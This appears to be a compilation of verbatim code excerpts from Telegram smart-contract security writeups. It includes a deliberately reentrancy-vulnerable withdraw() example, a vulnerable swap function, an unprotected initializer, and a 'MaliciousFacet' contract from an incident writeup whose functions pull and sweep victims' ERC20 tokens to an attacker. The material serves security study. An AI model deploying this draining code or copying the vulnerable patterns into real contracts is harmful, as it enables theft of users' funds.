## 78. How I Use the DeFi Watchdog Unified Security API to Secure Smart Contracts (Part 1)
- Source: `telegram writeups (verbatim excerpts)`

```
curl -X POST http://api.defi-watchdog.com:5001/api/analyze \
  -H "Content-Type: application/json" \
  -d '{"sourceCode": "pragma solidity ^0.8.0;\ncontract Test { ... }"}'
```

## 79. How I Use the DeFi Watchdog Unified Security API to Secure Smart Contracts (Part 1)
- Source: `telegram writeups (verbatim excerpts)`

```
# Python
import requests
contract = """
pragma solidity ^0.8.0;
contract Example {
    mapping(address => uint256) public balances;
    function withdraw() public {
        uint256 amount = balances[msg.sender];
        (bool success,) = msg.sender.call{value: amount}("");
        require(success);
        balances[msg.sender] = 0;
    }
}
"""
res = requests.post(
    "http://api.defi-watchdog.com:5001/api/analyze",
    json={"sourceCode": contract, "tools": ["slither", "semgrep"]}
)
print(res.json())
```

## 80. How I Use the DeFi Watchdog Unified Security API to Secure Smart Contracts (Part 1)
- Source: `telegram writeups (verbatim excerpts)`

```
const axios = require('axios');
const contract = `
pragma solidity ^0.8.0;
contract Example {
    mapping(address => uint256) public balances;
    function withdraw() public {
        uint256 amount = balances[msg.sender];
        (bool success,) = msg.sender.call{value: amount}("");
        require(success);
        balances[msg.sender] = 0;
    }
}
`;
axios.post('http://api.defi-watchdog.com:5001/api/analyze', {
    sourceCode: contract,
    tools: ['slither', 'semgrep']
}).then(res => {
    console.log(res.data);
});
```

## 81. Unprotected Swap() Function: A ERC777 Reentrancy Vulnerability
- Source: `telegram writeups (verbatim excerpts)`

```
function swap(uint8 tokenIndexFrom, uint8 tokenIndexTo, uint256 dx, uint256 minDy, uint256 deadline) external ensure(deadline) returns (uint256) {
        require(dx <= coins[tokenIndexFrom].balanceOf(msg.sender), "O3SwapPool: INSUFFICIENT_BALANCE");
        uint256 balanceBefore = coins[tokenIndexFrom].balanceOf(address(this));
        coins[tokenIndexFrom].safeTransferFrom(msg.sender, address(this), dx);
        uint256 transferredDx = coins[tokenIndexFrom].balanceOf(address(this)) - balanceBefore;
        (uint256 dy, uint256 dyFee) = _calculateSwap(tokenIndexFrom, tokenIndexTo, transferredDx);
        require(dy >= minDy, "O3SwapPool: INSUFFICIENT_OUTPUT_AMOUNT");
        uint256 dyAdminFee = dyFee * adminFee / FEE_DENOMINATOR / tokenPrecisionMultipliers[tokenIndexTo];
        balances[tokenIndexFrom] += transferredDx;
        balances[tokenIndexTo] -= dy + dyAdminFee;
        coins[tokenIndexTo].safeTransfer(msg.sender, dy);
        emit TokenSwap(msg.sender, transferredDx, dy, tokenIndexFrom, tokenIndexTo);
        return dy;
    }
```

## 82. **Overflow Ops**: The Complete Hands-On Guide 🛠️ to Integer Exploits in Ethereum ⚙️
- Source: `telegram writeups (verbatim excerpts)`

```
function testFuzz_Addition(uint256 a, uint256 b) public {
    unchecked {
        uint256 result = a + b;
        assert(result >= a); // This will fail if overflow occurs
    }
}
```

## 83. How $456K Walked Out of Aurellion Labs Through a Door Nobody Locked
- Source: `telegram writeups (verbatim excerpts)`

```
function initialize(address initialOwner) external initializer {
    _transferOwnership(initialOwner);
}
```

## 84. How $456K Walked Out of Aurellion Labs Through a Door Nobody Locked
- Source: `telegram writeups (verbatim excerpts)`

```
contract MaliciousFacet {
    function pullERC20(address token, address from, uint256 amount) external {
        (bool ok, bytes memory ret) = token.call(
            abi.encodeWithSelector(
                0x23b872dd, // transferFrom(address,address,uint256)
                from,
                address(this),
                amount
            )
        );
        require(ok && (ret.length == 0 || abi.decode(ret, (bool))), "pull transfer failed");
    }
```

## 85. How $456K Walked Out of Aurellion Labs Through a Door Nobody Locked
- Source: `telegram writeups (verbatim excerpts)`

```
function sweepERC20(address token, address to) external {
        (bool okBalance, bytes memory balRet) = token.staticcall(
            abi.encodeWithSelector(
                0x70a08231, // balanceOf(address)
                address(this)
            )
        );
        uint256 bal = abi.decode(balRet, (uint256));
        (bool ok, bytes memory ret) = token.call(
            abi.encodeWithSelector(
                0xa9059cbb, // transfer(address,uint256)
                to,
                bal
            )
        );
        require(ok && (ret.length == 0 || abi.decode(ret, (bool))), "sweep transfer failed");
    }
}
```

## 86. Unlocking the Web3 Vault
- Source: `telegram writeups (verbatim excerpts)`

```
POST / HTTP/2
Host: rpc.redacted-network.com
User-Agent: curl/8.15.0
Accept: */*
Content-Type: application/json
Content-Length: 106
{"jsonrpc":"2.0","method":"debug_traceBlockByNumber","params":["latest", {"tracer": "callTracer"}],"id":1}
```
